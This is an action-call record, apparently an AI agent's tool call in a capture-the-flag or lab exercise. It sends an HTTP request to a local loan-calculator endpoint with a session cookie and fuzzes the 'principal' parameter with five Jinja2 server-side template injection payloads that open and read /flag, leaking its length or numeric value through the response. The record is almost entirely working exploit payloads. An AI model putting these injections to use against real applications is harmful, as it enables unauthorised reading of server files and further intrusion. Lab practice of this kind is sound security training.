# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":6,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%print(open('/flag')|attr('read')()|list|length)%}","{%print(open('/flag')|attr('read')()|string|int)%}","{%print(open('/flag')|attr('read')()|length)%}","{%print(open('/flag')|attr('read')()|count('a'))%}","{%print(open('/flag')|attr('read')()|sum|map('int')|length)%}"]}},"identifier":"ssti_flag_numeric_channel"}
```

